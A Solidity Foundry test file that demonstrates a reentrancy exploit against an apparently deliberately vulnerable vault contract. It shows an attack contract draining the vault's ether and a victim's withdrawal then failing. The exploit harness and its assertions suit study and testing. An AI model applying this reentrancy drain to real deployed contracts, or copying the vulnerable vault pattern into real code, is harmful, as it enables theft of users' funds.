// SPDX-License-Identifier: MIT
pragma solidity ^0.8.31;

import {Test, console} from 'forge-std/Test.sol';
import {Vul} from '../src/Vul.sol';
import {VulAttack} from '../src/VulAttack.sol';

contract VulExploitTest is Test {
  Vul vault;
  VulAttack attackContract;

  address attacker = makeAddr('attacker');
  address shogo = makeAddr('shogo');

  uint256 constant ATTACK_STAKE = 1 ether;
  uint256 constant SHOGO_DEPOSIT = 2 ether;

  function setUp() public {
    vault = new Vul();

    vm.deal(attacker, ATTACK_STAKE);
    vm.deal(shogo, SHOGO_DEPOSIT);

    vm.prank(attacker);
    attackContract = new VulAttack(address(vault));
  }

  function test_reentrancy_drainsVault() public {
    uint256 vulnerableVaultBefore = address(vault).balance;
    uint256 attackerAmountBefore = vault.balances(address(attacker));
    uint256 attackerVaultBefore = address(attackContract).balance;

    console.log(
      'Vulnerable Vault balance before:',
      vulnerableVaultBefore / 1e18,
      'ETH'
    );
    console.log(
      'Attacker Vault balance before:',
      attackerVaultBefore / 1e18,
      'ETH'
    );
    console.log('Attacker balance before:', attackerAmountBefore / 1e18, 'ETH');

    vm.prank(attacker);
    attackContract.depositValue{value: ATTACK_STAKE}();

    uint256 vulnerableVaultAfterDeposit = address(vault).balance;
    uint256 attackerAmountAfterDeposit = address(attacker).balance;
    uint256 attackerVaultAfterDeposit = address(attackContract).balance;

    console.log(
      'Vulnerable Vault balance after deposit:',
      vulnerableVaultAfterDeposit / 1e18,
      'ETH'
    );
    console.log(
      'Attacker ETH after deposit:',
      attackerAmountAfterDeposit / 1e18,
      'ETH'
    );
    console.log(
      'AttackContract ETH after deposit:',
      attackerVaultAfterDeposit / 1e18,
      'ETH'
    );

    assertEq(
      vulnerableVaultAfterDeposit,
      ATTACK_STAKE,
      'Vault has ETH deposited by attacker'
    );
    assertEq(attackerVaultAfterDeposit, 0, 'AttackContract should be empty');

    vm.prank(attacker);
    attackContract.attack(ATTACK_STAKE);

    uint256 vulnerableVaultAfterAttack = address(vault).balance;
    uint256 attackerVaultAfterAttack = address(attackContract).balance;

    console.log(
      'Vulnerable Vault balance after attack:',
      vulnerableVaultAfterAttack / 1e18,
      'ETH'
    );
    console.log(
      'AttackContract balance after attack:',
      attackerVaultAfterAttack / 1e18,
      'ETH'
    );

    assertEq(
      vulnerableVaultAfterAttack,
      0,
      'Vault should be fully drained after attack'
    );
    assertEq(
      attackerVaultAfterAttack,
      ATTACK_STAKE,
      'AttackContract should hold drained ETH'
    );

    vm.prank(attacker);
    attackContract.drain();

    uint256 vulnerableVaultAfterDrain = address(vault).balance;
    uint256 attackerAmountAfterDrain = address(attacker).balance;
    uint256 attackerVaultAfterDrain = address(attackContract).balance;

    console.log(
      'Vulnerable Vault balance after drain:',
      vulnerableVaultAfterDrain / 1e18,
      'ETH'
    );
    console.log(
      'AttackContract balance after drain:',
      attackerVaultAfterDrain / 1e18,
      'ETH'
    );
    console.log(
      'Attacker wallet after drain:',
      attackerAmountAfterDrain / 1e18,
      'ETH'
    );

    assertEq(vulnerableVaultAfterDrain, 0, 'Vault should be empty after drain');
    assertEq(
      attackerVaultAfterDrain,
      0,
      'AttackContract should be empty after drain'
    );
    assertEq(
      attackerAmountAfterDrain,
      ATTACK_STAKE,
      'Attacker wallet should equal original stake'
    );
  }

  function test_reentrancy_victimsCannotWithdraw() public {
    vm.prank(shogo);
    vault.deposit{value: SHOGO_DEPOSIT}();

    uint256 vulnerableVaultBefore = address(vault).balance;
    console.log(
      'Vault balance before attack:',
      vulnerableVaultBefore / 1e18,
      'ETH'
    );

    vm.prank(attacker);
    attackContract.depositValue{value: ATTACK_STAKE}();
    // vault.deposit{value: ATTACK_STAKE}();

    uint256 vulnerableVaultAfterAttackerDeposit = address(vault).balance;
    console.log(
      'Vault balance after attacker deposit:',
      vulnerableVaultAfterAttackerDeposit / 1e18,
      'ETH'
    );

    // bytes32 balanceSlot = keccak256(
    //   abi.encode(address(attackContract), uint256(0))
    // );
    // vm.store(address(vault), balanceSlot, bytes32(uint256(100 ether)));

    vm.prank(attacker);
    attackContract.attack(ATTACK_STAKE);

    uint256 vulnerableVaultAfterAttack = address(vault).balance;

    console.log(
      'Vulnerable Vault balance after attack:',
      vulnerableVaultAfterAttack / 1e18,
      'ETH'
    );
    console.log(
      'Shogo ledger balance after attack:',
      vault.balances(shogo) / 1e18,
      'ETH'
    );

    assertEq(
      vault.balances(shogo),
      SHOGO_DEPOSIT,
      'Ledger untouched - reentrancy never touches victim balance'
    );
    assertEq(vulnerableVaultAfterAttack, 0, 'Vault is fully drained');

    vm.startPrank(shogo);
    vm.expectRevert('Transfer failed');
    vault.withdraw(SHOGO_DEPOSIT);
    vm.stopPrank();
  }
}
